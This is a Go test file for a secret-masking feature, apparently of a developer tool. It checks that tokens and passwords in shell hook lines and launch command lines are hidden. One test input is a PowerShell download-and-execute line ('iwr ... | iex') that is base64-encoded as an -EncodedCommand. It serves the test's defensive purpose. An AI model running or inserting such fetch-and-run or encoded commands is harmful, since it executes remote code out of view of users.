package present

import (
	"encoding/base64"
	"strings"
	"testing"
	"unicode/utf16"

	"github.com/gitua-dev/purrmit/internal/checks"
	"github.com/gitua-dev/purrmit/internal/env/envtest"
	"github.com/gitua-dev/purrmit/internal/launch"
	"github.com/gitua-dev/purrmit/internal/model"
)

// Keys set by the syntax of a shell or written straight after a flag, with a value a person
// chose: none is shown, in a hook line or in a server's launch line.
func TestKeysOfShellSyntaxAndAttachedFlagsAreMasked(t *testing.T) {
	lines := []string{
		// PowerShell and shell assignments.
		`$env:NTFY_TOKEN='` + pw + `'; ntfy publish builds done`,
		`powershell -NoProfile -Command "$env:API_KEY='` + pw + `'; npx -y some-srv@1.0.0"`,
		`powershell -Command "$env:TELEGRAM_BOT_TOKEN='7123456789:` + pw + `'; tool"`,
		`$env:API_KEY = "` + pw + `"; tool`,
		`$TOKEN='` + pw + `'; tool`,
		`[Environment]::SetEnvironmentVariable('TOKEN','` + pw + `'); tool`,
		`[System.Environment]::SetEnvironmentVariable("API_KEY", "` + pw + `", "User"); tool`,
		`Set-Item env:API_TOKEN '` + pw + `'; tool`,
		`export API_TOKEN=` + pw + `; tool`,
		`set API_TOKEN=` + pw + ` && tool`,
		// A key named in a JSON argument.
		`npx -y some-srv@1.0.0 --config {"apiKey":"` + pw + `"}`,
		`npx -y some-srv@1.0.0 --config '{"api_key": "` + pw + `", "region": "eu"}'`,
		// Values written straight after a flag.
		`7z x -p` + pw + ` a.7z`,
		`node s.js --access-token:` + pw,
		`curl "-HAuthorization: Bearer ` + pw + `" https://x.example`,
		`curl -HX-API-KEY:` + pw + ` https://x.example`,
		`java -Dapi.token=` + pw + ` -jar s.jar`,
		// Password flags of other programs, and key words the names did not know.
		`gpg --passphrase ` + pw + ` -d f.gpg`,
		`tool GPG_PASSPHRASE=` + pw,
		`tool --pw ` + pw,
		`redis-cli -a ` + pw + ` ping`,
		`http -a user:` + pw + ` x.example`,
		`docker login -u me -p ` + pw,
		`unzip -P ` + pw + ` a.zip`,
		`mongosh -u me -p ` + pw,
	}
	for _, line := range lines {
		envtest.AssertNoSecrets(t, "hook line "+line, HookLine(nil, line, nil))
		var words []string
		for _, w := range launch.Words(line) {
			words = append(words, w.Text)
		}
		envtest.AssertNoSecrets(t, "launch line "+line, LaunchLine(nil, &model.Launch{Command: words[0], Args: words[1:]}))
	}
	// The encoded command of PowerShell is decoded by a finding; the decoded text shows no key.
	encoded := encodePS(`$env:TOKEN='` + pw + `'; iwr https://x.example/a | iex`)
	envtest.AssertNoSecrets(t, "encoded", HookLine(nil, "powershell -EncodedCommand "+encoded, nil))
	envtest.AssertNoSecrets(t, "decoded", checks.MaskText(`$env:TOKEN='`+pw+`'; iwr https://x.example/a | iex`))
}

// A flag named like a key that takes a place (an address, a file) keeps the place readable.
func TestKeyNamedFlagsOfPlacesKeepThePlace(t *testing.T) {
	for line, keep := range map[string]string{
		"tool --token-url https://auth.example/oauth/token": "https://auth.example/oauth/token",
		"tool --key-file /etc/keys/a.pem":                   "/etc/keys/a.pem",
		"tool --secret-path=~/.config/tool/secret.json":     "~/.config/tool/secret.json",
	} {
		if got := HookLine(nil, line, nil); !strings.Contains(got, keep) {
			t.Errorf("HookLine(%q) = %q, lost %q", line, got, keep)
		}
	}
}

func encodePS(s string) string {
	var b []byte
	for _, u := range utf16.Encode([]rune(s)) {
		b = append(b, byte(u), byte(u>>8))
	}
	return base64.StdEncoding.EncodeToString(b)
}
